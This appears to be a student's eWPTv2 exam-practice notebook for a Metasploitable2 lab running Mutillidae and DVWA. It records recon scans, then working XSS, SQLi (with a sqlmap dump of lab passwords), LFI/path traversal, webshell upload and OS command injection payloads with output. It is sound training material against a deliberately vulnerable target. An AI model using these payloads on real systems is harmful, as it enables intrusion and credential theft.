# eWPTv2 EXAM SESSION: `YYYY-MM-DD`

**Start:** `HH:MM` · **Stop:** `HH:MM` · **Passing score:** `35 / 50 (70%)`

Command conventions, placeholders and output file naming are in [🧭 phase-walkthrough.md](<../4. FINAL STRUCTURE/01 - Info-Gathering-and-Recon/🧭 phase-walkthrough.md>). Do not repeat them here.

***

## 🧭 How to take notes

**Note first, paste nothing.** Write the command and one line of result, then save raw output to `recon/` and link the path. Pasting raw output costs time you need on the exam.

**Log only what matters** (one line each, in the Log section):

- Short title for the step, the command, and the question number if one applies.
- One-line result with the anchor you would need to reproduce it (port, version, path, status, size, param name).
- Output file path, if the output was saved.
- Skip a row entirely when the command found nothing new — a clean scan doesn't need a log line.

**Save to a file** when the output is longer than one screen (nmap, ffuf, gobuster, nikto, `openssl s_client`, `dig axfr`) or when you will need to grep it again. Quick `curl -I` or `dig +short` checks do not need a file.

**Do not note:** raw output, tool banners, wordlist progress, repeated 404s, or the same scan run twice. Write a dead end in one line only when it rules out a path, so you do not retry it.

**Pivot anchors:** every discovery names the next step. Examples: `Apache 2.2.8 → check version-specific CVEs`, `robots Disallow /private/ → add to Burp scope and ffuf list`, `param id numeric → SQLi check`.

**Big-picture check** before you switch phase:
- Every open web port is mapped to a host in the target map.
- Every web host has a root crawl and a directory brute force.
- Subdomains from DNS and SecLists brute force are either tested or ruled out.

***

## 🗂 Where information goes

| Section | Holds | Updated |
|---|---|---|
| Target map | IP, app name, stack, status | Once at start, then per target |
| Log | Commands with a relevant result, one line each | Live, as you run each command |
| Discoveries (per target) | Facts with anchors: versions, paths, headers, params | After each scan |
| Findings | Confirmed vulnerabilities only, with evidence file | When confirmed |
| Credentials tracker | Every cred, hash, token and key | When found |
| Question scratchpad | Question number → where the answer is | When a question is read |
| Next steps | Ideas that came from discoveries | Continuously |

***

## 🗺 TARGET INFRASTRUCTURE MAP

*Map IPs to apps and technologies as soon as the exam starts, so each question stays tied to the right host.*

| Target | App / role | Stack (web, lang, DB, OS) | Status |
| :----- | :--------- | :------------------------ | :----- |
| `172.20.0.2` | `Metasploitable2` | `` | [ ] |

***

## 📜 LOG

*One line per command. Newest at the bottom.*

| Title | Command (short) | Result (one line) | Output file |
| :---- | :--------------- | :----------------- | :----------- |
| `Full port scan` | `nmap -Pn -n -sC -sV -p- --min-rate 1000 meta2 -oN recon/nmap-full-meta2.txt` | `Main services: ftp, http, mysql, postgresql, ` | `recon/nmap-full-meta2.txt` |
| `Web ports scan` | `nmap -Pn -n -sV -p 80,514 --script http-enum,http-title,http-methods,http-robots.txt meta2 -oN recon/nmap-http-meta2.txt` | `Apache, methods allowed, ` | `recon/nmap-http-meta2.txt` |
| `Fingerprinting` | `whatweb -v "http://meta2/mutillidae" > recon/whatweb-mutillidae-80.txt` | `Stack and versions` | `recon/whatweb-,utillidae-80.txt` |
| `Bruteforcing` | `ffuf -u "http://meta2/mutillidae/FUZZ" -w /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt -e php -mc all -fc 404 -ac -t 10 -o recon/ffuf-dirs-mutillidae -of all` | `Hidden directories and files` | `ffuf-dirs-mutillidae.html` |
| `Backups` | `ffuf -u "ffuf -u "http://meta2/mutillidae/FUZZ" -w /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt -e .bak,.old,.swp,.tmp,~,.zip,.tar.gz,.sql,.orig,.save,.env -mc 200 -ac -t 10 -o recon/ffuf-backups-mutillidae -of all` | `Hidden backup files` | `ffuf-backups-mutillidae.html` |

***

## 🛠 TARGET: `172.20.0.2 (meta2)`

### 0. Overview & questions

- **Role / description:** `Entry point for further services / apps / db's`
- **Underlying machines and services**:
    - DVWA
    - Mutillidae
    - DAV
    - Twiki
    - phpMyAdmin
- **Related questions:** `Qxx, Qyy`

### 1. Discoveries

#### 1.1. Metasploitable 2

- **Server banner:** `Apache httpd 2.2.8 ((Ubuntu) DAV/2)`
- **Title**: `Metasploitable2 - Linux`
- **Accepted methods:** `GET HEAD POST OPTIONS`
- **Hidden paths**:
```markdown
|   /test/: Test page
|   /phpinfo.php: Possible information file
|   /phpMyAdmin/: phpMyAdmin
|   /doc/: Potentially interesting directory w/ listing on 'apache/2.2.8 (ubuntu) dav/2'
|   /icons/: Potentially interesting folder w/ directory listing
|_  /index/: Potentially interesting folder
```
- **Stack**: 
    - `PHP Version 5.2.4-2ubuntu5.10`    
    - `FTP enabled`
    - `MySQL 5.0.51a`
    - `OpenSSL 0.9.8g 19 Oct 2007`
    - `Session cookie: PHPSESSID=a894c3102d120b1a9d5c9cddaef5eb9f`


#### 1.2 Mutillidae

*Facts that look like exam material: versions, paths, headers, error messages, parameters. Each one carries its pivot.*

- **Server banner:** `Apache httpd 2.2.8 ((Ubuntu) DAV/2)`
- **Title**: `Mutillidae`
- **Accepted methods:** `-`
- **Framework / tech:**
    - `Apache httpd 2.2.8 ((Ubuntu) DAV/2)`
    - `PHP Version 5.2.4-2ubuntu5.10`
    - `FTP enabled`
    - `MySQL 5.0.51a`
    - `OpenSSL 0.9.8g 19 Oct 2007`
    - `JQuery`
- **Hidden paths / files / fields:** 
    - Vulnerabilities declared: `http://meta2/mutillidae/documentation/vulnerabilities.php`
    - Test scripts: `http://meta2/mutillidae/documentation/Mutillidae-Test-Scripts.txt`
- **Comments**:
    - `example`
- **JS files**:
    - `http://meta2/mutillidae/javascript/html5-secrets.js`
- **Cookies**:
    - `PHPSESSID`
- **Metafiles:**
    - robots.txt
        - User-agent: *
        - `Disallow: ./passwords/`
        - `Disallow: ./config.inc`
        - `Disallow: ./classes/`
        - `Disallow: ./javascript/`
        - `Disallow: ./owasp-esapi-php/`
        - `Disallow: ./documentation/`
- **Paths and parameters**:
    - GET
        - Authentication (**important**): `?page=login.php`
        - Registration (**important**): `?page=register.php`
        - Database (**important**): `/mutillidae/index.php?page=set-up-database.php`
        - `http://meta2/mutillidae/index.php?page=user-info.php&username=dsa&password=das&user-info-php-submit-button=View+Account+Details`
        - `http://meta2/mutillidae/`
        - `http://meta2/mutillidae/index.php`
        - `http://meta2/mutillidae/index.php?page`
            - home
            - notes
            - change-log.htm
            - php-errors
            - usage-instructions
            - login
            - show-log
            - add-to-your-blog
            - browser-info
            - capture-data
            - credits
            - dns-lookup
            - documentation
            - html5-storage
            - installation
            - password-generator
            - pen-test-tool-lookup
            - register
            - secret-administrative-pages
            - set-background-color
            - site-footer-xss-discussion
            - source-viewer
            - text-file-viewer
            - user-info
                - username
                - password
                - user-info-php-submit-button
            - view-someones-blog
            - user-poll
                - choice
                - initials
                - user-poll-php-submit-button
            - redirectandlog
                - forwardurl
        - `http://meta2/mutillidae/index.php?do`
    - POST
        - `/mutillidae/index.php`
            - `DOMStorageKey`
            - `DOMStorageItem`
            - `SessionStorageType`
        - `/mutillidae/index.php?page=dns-lookup.php`
            - `target_host`
            - `dns-lookup-php-submit-button`
        - `/mutillidae/index.php?page=pen-test-tool-lookup.php`
            - `ToolID`
            - `pen-test-tool-lookup-php-submit-button`
        - `/mutillidae/index.php?page=set-background-color.php`
            - `background_color`
            - `set-background-color-php-submit-button`
        - `/mutillidae/index.php`
            - `page`
            - `phpfile`
            - `source-file-viewer-php-submit-button`
        - `/mutillidae/index.php?page=text-file-viewer.php`
            - `textfile`
            - `text-file-viewer-php-submit-button`
        - `/mutillidae/index.php?page=view-someones-blog.php`
            - `author`
            - `view-someones-blog-php-submit-button`
        - `mutillidae/index.php?page=add-to-your-blog.php`
            - `csrf-token`
            - `blog_entry`
            - `add-to-your-blog-php-submit-button`
        - `mutillidae/index.php?page=login.php`
            - `username`
            - `password`
            - `login-php-submit-button`
        - `mutillidae/index.php?page=register.php`
            - `username`
            - `password`
            - `confirm_password`
            - `my_signature`
            - `register-php-submit-button`
- **Entry points**:
    - User info form
    - Login form
    - Register form
    - View someones blog form
    - Add new blog
    - Pages:
        - site-footer-xss-discussion.php
        - html5-storage.php
        - capture-data.php
        - dns-lookup.php
        - password-generator.php
        - user-poll.php
        - set-background-color.php
        - pentest-lookup.php
- **Headers**:
    - Request
        - `Referer`
        - `Host`
        - `Cookie`
            - showhints
            - PHPSESSID
        - `Origin`
    - Response
        - `X-Powered-By`
        - `Server`
        - `Set-Cookie`
        - `Logged-In-User`

#### 1.3 DVWA

*Facts that look like exam material: versions, paths, headers, error messages, parameters. Each one carries its pivot.*

- **Server banner:** `Apache httpd 2.2.8 ((Ubuntu) DAV/2)`
- **Title**: `Damn Vulnerable Web Application`
- **Accepted methods:** `-`
- **Framework / tech:**
- **Hidden paths / files:** 
    - `/example`
- **Metafiles:** `robots.txt` Disallow `<paths>`
- **Parameters:** `?placeholder`
- **Interesting paths**:
    - GET
        - Authentication: `example.php`

#### 1.4 phpMyAdmin

*Facts that look like exam material: versions, paths, headers, error messages, parameters. Each one carries its pivot.*

- **Server banner:** `Apache httpd 2.2.8 ((Ubuntu) DAV/2)`
- **Title**: `Damn Vulnerable Web Application`
- **Accepted methods:** `-`
- **Framework / tech:**
- **Hidden paths / files:** 
    - `/example`
- **Metafiles:** `robots.txt` Disallow `<paths>`
- **Parameters:** `?placeholder`
- **Interesting paths**:
    - GET

### 2. Findings

*Divide in two blocks: gathering and finding. Gathering should be quick and straightforward. Finding should be concise and contain the successful payload. Think about merging both*

#### `WSTG-INPV-01` · `Reflected XSS`

- **Related questions:** `Qxx`
- **URL / parameter:** `curl -sk "http://meta2/mutillidae?page=zzXSS9f2a" | grep -c "zzXSS9f2a"`
- **Type and technique:** `GET XSS reflected`
- **Evidence:** `All chars accepted`
- **Flag / value:** ```page=zzXSS9f2a'\"<>\`\\\${{7*7}}```
- **Impact:** `HTML injection with <script>`
- **Target**: `HTML href attribute`
- **Payload**: `page?="></a><script>alert(1);</script>`

#### `WSTG-INPV-01` · `Reflected XSS`

- **Related questions:** `Qxx`
- **URL / parameter:** `curl -sk -X POST -d "target_host=zzXSS9f2a&dns-lookup-php-submit-button=zzXSS9f2a" -H "application/x-www-form-urlencoded" "http://meta2/mutillidae/index.php?page=dns-lookup.php" | grep -c "zzXSS9f2a"`
- **Type and technique:** `POST XSS reflected`
- **Evidence:** all chars - pseudo chars
- **Flag / value:**
    - ```zzXSS9f2a'"<>`\${{7*7}}```
    - ```zzXSS9f2a'&quot;&lt;&gt;`\${{7*7}}```
- **Impact:** `HTML injection with <script>`
- **Target**: `HTML body`
- **Payload**: `page?=</p><script>alert(document.domain)</script>`
- **Tags allowed**: `script img svg body input iframe details math marquee`
- **Attributes allowed**: `onerror onload onfocus onmouseover onpointerover ontoggle`

#### `WSTG-INPV-01` · `Reflected XSS`

- **Related questions:** `Qxx`
- **URL / parameter:** `curl -sk -X POST -d "ToolID=zzXSS9f2a&pen-test-tool-lookup-php-submit-button=zzXSS9f2a" -H "application/x-www-form-urlencoded" "http://meta2/mutillidae/index.php?page=pen-test-tool-lookup.php" | grep -c "zzXSS9f2a"" | grep -c "zzXSS9f2a"`
- **Type and technique:** `POST XSS reflected`
- **Evidence:** all chars - pseudo chars
- **Flag / value:**
    - ```zzXSS9f2a'"<>`\${{7*7}}```
    - ```zzXSS9f2a'&quot;&lt;&gt;`\${{7*7}}```
- **Impact:** `HTML injection with <script> / JS injection`
- **Target**: `HTML body / JavaScript`
- **Payloads**: 
    - Causing error, so HTML is injected in body through JavaScript: `ToolID='''[['</td><script>alert(document.domain)</script>`
    - Breaking the JSON at JavaScript: `12312321"}});alert(document.domain);--`
- **Tags allowed**: `script img svg body input iframe details math marquee`
- **Attributes allowed**: `onerror onload onfocus onmouseover onpointerover ontoggle`


#### `WSTG-INPV-01` · `Reflected XSS`

- **Related questions:** `Qxx`
- **URL / parameter:** `curl -sk -X POST -d "background_color=zzXSS9f2a&set-background-color-php-submit-button=zzXSS9f2a" -H "application/x-www-form-urlencoded" "http://meta2/mutillidae/index.php?page=set-background-color.php" | grep -c "zzXSS9f2a" | grep -c "zzXSS9f2a"`
- **Type and technique:** `POST XSS reflected`
- **Evidence:** all chars - pseudo chars
- **Flag / value:**
    - ```zzXSS9f2a'"<>`\${{7*7}}```
    - ```zzXSS9f2a'&quot;&lt;&gt;`\${{7*7}}```
- **Impact:** `HTML injection with <script>`
- **Target**: `HTML body`
- **Payloads**: 
    - Close style attribute and proceed with injection: `background_color="><script>alert(document.domain)</script>`
- **Tags allowed**: `script img svg body input iframe details math marquee`
- **Attributes allowed**: `onerror onload onfocus onmouseover onpointerover ontoggle`

#### `WSTG-INPV-01` · `Reflected XSS`

- **Related questions:** `Qxx`
- **URL / parameter:** `curl -sk -X POST -d "textfile=zzXSS9f2a&text-file-viewer-php-submit-button=zzXSS9f2a" -H "application/x-www-form-urlencoded" "http://meta2/mutillidae/index.php?page=text-file-viewer.php" | grep -c "zzXSS9f2a"`
- **Type and technique:** `POST XSS reflected`
- **Evidence:** all chars - pseudo chars
- **Flag / value:**
    - ```zzXSS9f2a'"<>`\${{7*7}}```
    - ```zzXSS9f2a'&quot;&lt;&gt;`\${{7*7}}```
- **Impact:** `HTML injection with <script>`
- **Target**: `HTML body`
- **Payloads**: 
    - Direct html body injection (full chars): `textfile=</p><script>alert(document.domain)</script>`
- **Tags allowed**: `script img svg body input iframe details math marquee`

#### `WSTG-INPV-01` · `Reflected XSS`

- **Related questions:** `Qxx`
- **URL / parameter:** `curl -sk -X POST -d "csrf-token=zzXSS9f2a&blog_entry=zzXSS9f2a&add-to-your-blog-php-submit-button=zzXSS9f2a" -H "application/x-www-form-urlencoded" "http://meta2/mutillidae/index.php?page=add-to-your-blog.php" | grep -c "zzXSS9f2a"`
- **Type and technique:** `POST XSS reflected`
- **Evidence:** all chars - pseudo chars
- **Flag / value:**
    - ```zzXSS9f2a'"<>`\${{7*7}}```
    - ```zzXSS9f2a'&quot;&lt;&gt;`\${{7*7}}```
- **Impact:** `HTML injection with <script>`
- **Target**: `HTML body`
- **Payloads**: 
    - Direct html body injection (no errors): `</td><script>alert(document.domain)</script>`
    - Causing error, so HTML is injected in body through JavaScript: `'''[]</td><script>alert(document.domain)</script>`
- **Tags allowed**: `script img svg body input iframe details math marquee`
- **Attributes allowed**: `onerror onload onfocus onmouseover onpointerover ontoggle`

#### `WSTG-INPV-01` · `Reflected XSS`

- **Related questions:** `Qxx`
- **URL / parameter:** `curl -sk -X POST -d "username=zzXSS9f2a&password=zzXSS9f2a&confirm_password=zzXSS9f2a&my_signature=zzXSS9f2a&register-php-submit-button=zzXSS9f2a" -H "application/x-www-form-urlencoded" "http://meta2/mutillidae/index.php?page=register.php" | grep -c "zzXSS9f2a"`
- **Type and technique:** `POST XSS reflected`
- **Evidence:** all chars - pseudo chars
- **Flag / value:**
    - ```zzXSS9f2a'"<>`\${{7*7}}```
    - ```zzXSS9f2a'&quot;&lt;&gt;`\${{7*7}}```
- **Impact:** `HTML injection with <script>`
- **Target**: `HTML body`
- **Payloads**: 
    - Direct html body injection (no errors): `</h2><script>alert(document.domain)</script>`
- **Tags allowed**: `script img svg body input iframe details math marquee`
- **Attributes allowed**: `onerror onload onfocus onmouseover onpointerover ontoggle`

#### `WSTG-INPV-01` · `Reflected XSS`

- **Related questions:** `Qxx`
- **URL / parameter:** `curl -sk -X POST -d "username=zzXSS9f2a&password=zzXSS9f2a&login-php-submit-button=zzXSS9f2a" -H "application/x-www-form-urlencoded" "http://meta2/mutillidae/index.php?page=login.php" | grep -c "zzXSS9f2a"`
- **Type and technique:** `POST XSS reflected`
- **Evidence:** all chars - pseudo chars
- **Flag / value:**
    - ```zzXSS9f2a'"<>`\${{7*7}}```
    - ```zzXSS9f2a'&quot;&lt;&gt;`\${{7*7}}```
- **Impact:** `HTML injection with <script>`
- **Target**: `HTML body`
- **Payloads**: 
    - Direct html body injection (no errors): `'''[[</td><script>alert(document.cookie)</script>`
- **Tags allowed**: `script img svg body input iframe details math marquee`   
- **Attributes allowed**: `onerror onload onfocus onmouseover onpointerover ontoggle`

#### `WSTG-INPV-02` · `Stored XSS`

- **Related questions:** `Qxx`
- **URL / parameter:** `http://meta2/mutillidae/index.php?page=add-to-your-blog.php`
- **Evidence:** all chars
- **Type and technique:** `Stored XSS`
- **Payload:** `csrf-token=SecurityIsDisabled&blog_entry=<script>alert(document.cookie)</script>&add-to-your-blog-php-submit-button=Save+Blog+Entry`
- **Target:** `HTML body`
- **Impact:** `HTML body injection`

#### `WSTG-INPV-02` · `Stored XSS`

- **Related questions:** `Qxx`
- **URL / parameter:** 
    - `http://meta2/mutillidae/index.php?page=regiser.php`
    - `http://meta2/mutillidae/index.php?page=login.php`
- **Evidence:** all chars
- **Type and technique:** `Stored XSS`
- **Payload:** `username=%3Cscript%3Ealert%28document.cookie%29%3C%2Fscript%3E&password=zzXSS9f2a&confirm_password=zzXSS9f2a&my_signature=zzXSS9f2a&register-php-submit-button=Create+Account`
- **Target:** `HTML body`
- **Impact:** `XSS injection in both post redirection page when submitting register and also after login`

#### `WSTG-INPV-02` · `Stored XSS`

- **Related questions:** `Qxx`
- **URL / parameter:** 
    - `http://meta2/mutillidae/index.php?page=add-to-your-blog.php`
- **Evidence:** all chars
- **Type and technique:** `Stored XSS`
- **Payload:** Set cookie `username=admin;uid=1`
- **Target:** `Cookie injection`
- **Impact:** `Blog entry is saved under the admin profile`

#### `WSTG-INPV-05` · `SQLi - Authentication bypass`

- **Related questions:** `Qxx`
- **URL / parameter:** `http://meta2/mutillidae/index.php?page=user-info.php&username=%27+or+1%3D1--+-&password=&user-info-php-submit-button=View+Account+Details`
- **Type and technique:** `string SQLi`
- **Evidence:** `at passwords part`
- **Impact:** `all passwords leaked`

#### `WSTG-INPV-05` · `Login - Boolean-based, error based and union based`

- **Related questions:** `Qxx`
- **URL / parameter:** `POST /mutillidae/index.php?page=login.php HTTP/1.1`
- **Type and technique:** `boolean based, error based and union based`
- **Evidence:** `sqlmap -r login-request.txt --batch --technique=BEUSQ --risk=1 --threads=2 --level=1 --proxy=http://127.0.0.1:8080`

#### `WSTG-INPV-05` · `SQLi - DB info leaked`

- **Related questions:** `Qxx`
- **URL / parameter:** 
    - Current db: `sqlmap -r login-request.txt --current-db --batch --technique=BEUSQ --risk=1 --threads=2 --level=1 --proxy=http://127.0.0.1:8080`
    - Tables: `sqlmap -r login-request.txt --batch --technique=BEUSQ -D owasp10 --tables --risk=1 --threads=2 --level=1 -p password --proxy=http://127.0.0.1:8080`
    - Columns: `sqlmap -r login-request.txt --batch --technique=BEUSQ -D owasp10 -T accounts --columns --risk=1 --threads=2 --level=1 -p password --proxy=http://127.0.0.1:8080`
- **Type and technique:** `sqlmap`
- **Flag / value:**
    - DB: `owasp-10`
    - Tables: 
    ```
    +----------------+
    | accounts       |
    | blogs_table    |
    | captured_data  |
    | credit_cards   |
    | hitlog         |
    | pen_test_tools |
    +----------------+
    ```
    - Columns: 
        - Accounts: 
    ```
    +-------------+------------+
    | Column      | Type       |
    +-------------+------------+
    | cid         | int(11)    |
    | is_admin    | varchar(5) |
    | mysignature | text       |
    | password    | text       |
    | username    | text       |
    +-------------+------------+
    ```
    - Dump:
    ```
    +-----+----------+--------------+-----------+-----------------------------+
    | cid | is_admin | password     | username  | mysignature                 |
    +-----+----------+--------------+-----------+-----------------------------+
    | 1   | TRUE     | adminpass    | admin     | Monkey!                     |
    | 2   | TRUE     | somepassword | adrian    | Zombie Films Rock!          |
    | 3   | FALSE    | monkey       | john      | I like the smell of confunk |
    | 4   | FALSE    | password     | jeremy    | d1373 1337 speak            |
    | 5   | FALSE    | password     | bryce     | I Love SANS                 |
    | 6   | FALSE    | samurai      | samurai   | Carving Fools               |
    | 7   | FALSE    | password     | jim       | Jim Rome is Burning         |
    | 8   | FALSE    | password     | bobby     | Hank is my dad              |
    | 9   | FALSE    | password     | simba     | I am a cat                  |
    | 10  | FALSE    | password     | dreveil   | Preparation H               |
    | 11  | FALSE    | password     | scotty    | Scotty Do                   |
    | 12  | FALSE    | password     | cal       | Go Wildcats                 |
    | 13  | FALSE    | password     | john      | Do the Duggie!              |
    | 14  | FALSE    | 42           | kevin     | Doug Adams rocks            |
    | 15  | FALSE    | set          | dave      | Bet on S.E.T. FTW           |
    | 16  | FALSE    | pentest      | ed        | Commandline KungFu anyone?  |
    | 17  | NULL     | das          | das       | das                         |
    | 18  | NULL     | das          | das       | das                         |
    | 19  | NULL     | das          | das       | das                         |
    | 20  | NULL     | das          | 1         | das                         |
    | 21  | NULL     | das          | 1 AND 1=1 | das                         |
    | 22  | NULL     | das          | 0         | das                         |
    | 23  | NULL     | 1            | das       | das                         |
    | 24  | NULL     | 0            | das       | das                         |
    | 25  | NULL     | 1 AND 1=1    | das       | das                         |
    +-----+----------+--------------+-----------+-----------------------------+

    ```

#### `WSTG-ATHZ-01` · `Secret administrative pages`

- **Related questions:** `Qxx`
- **URL / parameter:** `http://meta2/mutillidae/index.php?page=php://filter/convert.base64-encode/resource=index.php`
- **Type and technique:** `LFI escalation`
- **Flag / value:** `Secret pages exposed`
- **Evidence**:
```
   		case "secret.php":
   		case "admin.php":
   		case "_adm.php":
   		case "_admin.php":
   		case "root.php":
   		case "administrator.php":
   		case "auth.php":
   		case "hidden.php":
   		case "console.php":
   		case "conf.php":
   		case "_private.php":
   		case "private.php":
   		case "access.php":
   		case "control.php":
   		case "control-panel.php":
```

#### `WSTG-ATHZ-01` · `Data exfiltration`

- **Related questions:** `Qxx`
- **URL / parameter:**
    - `GET /mutillidae/index.php?page=../../../etc/passwd HTTP/1.1`
    - `POST /mutillidae/index.php?page=source-viewer.php HTTP/1.1`
        - `page=../../../etc/passwd&phpfile=user-poll.php&source-file-viewer-php-submit-button=View+File`
    - `POST /mutillidae/index.php?page=text-file-viewer.php HTTP/1.1`
        - `textfile=../../../etc/passwd&text-file-viewer-php-submit-button=View+File`
- **Type and technique:** `LFI / Path traversal`
- **Flag / value:** `Passwords exposed`
- **Evidence:**
    ```text 
    root:x:0:0:root:/root:/bin/bash daemon:x:1:1:daemon:/usr/sbin:/bin/sh bin:x:2:2:bin:/bin:/bin/sh sys:x:3:3:sys:/dev:/bin/sh sync:x:4:65534:sync:/bin:/bin/sync games:x:5:60:games:/usr/games:/bin/sh man:x:6:12:man:/var/cache/man:/bin/sh lp:x:7:7:lp:/var/spool/lpd:/bin/sh mail:x:8:8:mail:/var/mail:/bin/sh news:x:9:9:news:/var/spool/news:/bin/sh uucp:x:10:10:uucp:/var/spool/uucp:/bin/sh proxy:x:13:13:proxy:/bin:/bin/sh www-data:x:33:33:www-data:/var/www:/bin/sh backup:x:34:34:backup:/var/backups:/bin/sh list:x:38:38:Mailing List Manager:/var/list:/bin/sh irc:x:39:39:ircd:/var/run/ircd:/bin/sh gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/bin/sh nobody:x:65534:65534:nobody:/nonexistent:/bin/sh libuuid:x:100:101::/var/lib/libuuid:/bin/sh dhcp:x:101:102::/nonexistent:/bin/false syslog:x:102:103::/home/syslog:/bin/false klog:x:103:104::/home/klog:/bin/false sshd:x:104:65534::/var/run/sshd:/usr/sbin/nologin msfadmin:x:1000:1000:msfadmin,,,:/home/msfadmin:/bin/bash bind:x:105:113::/var/cache/bind:/bin/false postfix:x:106:115::/var/spool/postfix:/bin/false ftp:x:107:65534::/home/ftp:/bin/false postgres:x:108:117:PostgreSQL administrator,,,:/var/lib/postgresql:/bin/bash mysql:x:109:118:MySQL Server,,,:/var/lib/mysql:/bin/false tomcat55:x:110:65534::/usr/share/tomcat5.5:/bin/false distccd:x:111:65534::/:/bin/false user:x:1001:1001:just a user,111,,:/home/user:/bin/bash service:x:1002:1002:,,,:/home/service:/bin/bash telnetd:x:112:120::/nonexistent:/bin/false proftpd:x:113:65534::/var/run/proftpd:/bin/false statd:x:114:65534::/var/lib/nfs:/bin/false snmp:x:115:65534::/var/lib/snmp:/bin/false

    ```

#### `WSTG-ATHZ-01` · `OS command execution`

- **Related questions:** `Qxx`
- **URL / parameter:** `http://meta2/mutillidae/index.php?page=../../../var/lib/php5/sess_242bd7873ca3a9b736a0b1cc6a894ea0&cmd=id`
- **Type and technique:** `OS command execution`
- **Evidence:** 
```
showhints|s:1:"1";hints-enabled|s:27:"Enabled (1 - 5cr1pt K1dd1e)";security-level|s:1:"0";loggedin|s:4:"True";logged_in_user|s:30:"uid=33(www-data) gid=33(www-data) groups=33(www-data) ";logged_in_usersignature|s:5:"des ";uid|s:2:"19";is_admin|N;
```

#### `WSTG-BUSL-08 · WSTG-BUSL-09` · `File upload at DWVA`

- **Related questions:** `Qxx`
- **URL / parameter:** `http://meta2/dvwa/hackable/uploads/shell.php.jpg?cmd=id`
- **Type and technique:** `File upload`
- **Evidence:** `uid=33(www-data) gid=33(www-data) groups=33(www-data)`
- **Flag / value:** `Command injection`

#### `WSTG-BUSL-08 · WSTG-BUSL-09` · `OS command injection`

- **Related questions:** `Qxx`
- **URL / parameter:** `
    - `http://meta2/mutillidae/index.php?page=dns-lookup.php`
        - target_host: `| id`
- **Type and technique:** `OS Command injection`
- **Evidence:** `uid=33(www-data) gid=33(www-data) groups=33(www-data)`

#### `WSTG-BUSL-08 · WSTG-BUSL-09` · `OS command injection`

- **Related questions:** `Qxx`
- **URL / parameter:** `
    - `http://meta2/mutillidae/index.php?page=dns-lookup.php`
        - target_host: `; ping -c 10 127.0.0.1`
- **Type and technique:** `OS Command injection`
- **Impact:** execution confirmation
- **Evidence:**
```
PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.049 ms
64 bytes from 127.0.0.1: icmp_seq=2 ttl=64 time=0.084 ms
64 bytes from 127.0.0.1: icmp_seq=3 ttl=64 time=0.064 ms
64 bytes from 127.0.0.1: icmp_seq=4 ttl=64 time=0.075 ms
64 bytes from 127.0.0.1: icmp_seq=5 ttl=64 time=0.066 ms
64 bytes from 127.0.0.1: icmp_seq=6 ttl=64 time=0.066 ms
64 bytes from 127.0.0.1: icmp_seq=7 ttl=64 time=0.070 ms
64 bytes from 127.0.0.1: icmp_seq=8 ttl=64 time=0.101 ms
64 bytes from 127.0.0.1: icmp_seq=9 ttl=64 time=0.035 ms
64 bytes from 127.0.0.1: icmp_seq=10 ttl=64 time=0.069 ms

--- 127.0.0.1 ping statistics ---
10 packets transmitted, 10 received, 0% packet loss, time 9195ms
rtt min/avg/max/mdev = 0.035/0.067/0.101/0.020 ms
```

#### `<WSTG-ID>` · `<Finding title>`

- **Related questions:** `Qxx`
- **URL / parameter:** `<URL>` / `<param>`
- **Type and technique:** `<type>`, `<payload or technique>`
- **Evidence:** `recon/<file>` (line `<n>`), or screenshot
- **Flag / value:** `<value>`
- **Impact:** `<one line>`

### 3. Next steps

- [ ] `<next step>` (from discovery `<n>`)

### 4. Lessons

**Recon**

- During the recon phase, you can start to identify, at the same time, which inputs are reflected, stored or DOM for the XSS phase. Just note that down and keep moving. That eliminates manual curl phase to identify Stored XSS, for example
- **Important**: improve this phase so it's clear which are the main candidates for each vulnerability. In the reconnaissance you can save time by looking ahead the potential traits for each and get straight to the point in each vulnerability phase.

**XSS**

- When discovering DOM XSS, instead of doing it with curl and for / while loops, gathering manually all js urls, saved them into a txt file and grep each line
- Very important: work in the identification phase and find out the best way to perform it. Right now there are operations taking too much time only for this phase.
- Headers and cookies. It's enough with the ones in the guide? Should be performed page by page?
- Sweep whole application vs based on questions. Analyze this. The idea would be following a methodology but not trapping yourself into a rabgitbit hole. **Review identification**
- I'll say it again: XSS identification phase! We need to accelerate that. Study how can you leverage in BS in order to speed things up.

**SQLi**

- In SQLi, when identifying source parameters, regular ones, such as GET/POST parameters, text fields, search boxes or form values, are clear. But what happens with cookies and headers? Should we exploit the ones already appear in the requests caught by BurpSuite or, rather, adding more on our own?
- Improvements at SQLi (all engines)
    - Include builtin operations
    - Include common table names and its column names
    - Include common parsing operations
    - And remaining, important operations seen in PS
- Recreate lite version of phase walkthrough. In the prompt, include:
    - Forget about the structure we've been working with
    - Create a new workflow structure on your own. Only conditions are: that targets a specific phase and that involves everything needed for the eWPTv2
    - As thin as possible: don't overload the guide with complicated steps such as many curl calls that can be tested manually. It's just an example. 
        - Just list all actions in the most efficient way. Remark the important tricks. For example, how to probe with different inputs in order to infer the underlying SQL engine
- Which material can be prepared in advance? Premade queries/templates?
- Pages have to be quickly accessed and thiner. Avoid duplications. Centered on exactly the necessary.
- Clearly clarify which are the most important links between recon and further phases (for example, for SQLi, param inventory)
- **Again**: many manual recon operations, such SQLi curls at block b, are really time consuming. Accelerate this doing the investigation on hand (for post you can even use the repeater)
    - The more I advance through this block B, I realize that is a huge step back using curl instead of BurpSuite. With the repeater, you can send those probes in seconds. In curl, though, you need to craft each payload manually through the CLI then comparing the results reading it. In BurpSuite you even have the rendered html, which gives you directly the result. We need to replace this curl/CLI inspection with BurpSuite inspection instead! (only using if makes a real difference)
    - What would need to change in block b: instead of crafting curl commands, just list the actions and the probes you need to send. Maintain, nonetheless, the rest of guidance descriptions (what to do with the reuslt, next steps, etc, etc)
    - There's another block d, naming the engine, which is easy to identify just by looking instead of crafting, executing and analyzing manual commands. The walkthrough is definitely not time efficient.
    - The links and relations between blocks is not clear at all. It's messy. That part needs attention and refactoring: build a strong methodology of steps (now is scattered all around the guide) that is clear, concise and straight to the point
- Remove introductory parts. Reduce noise on initial explanations. Maintain just the core, global knowledge about the steps you need to perform. Everything else is noise
- **Again**: block d, step 2. No need for curls, you can do that directly on the browser. Therefore, the phase should be just listing the 2 techniques you need to perform, order by and union. End.
- **Filtering in sqlmap by parameter matters**
    - That filtering with parameter is covered in further sqlmap steps in the guide. Maintain and extend with current db, tables and columns switches
- Lite version: include the skeleton only with key steps, as a flow diagram. It should contain, though, the explicit payload. The theoretical examples can be skipped, as the diagram should be self explanatory. The idea is that it can be used as a set of instructions to directly work on the exam
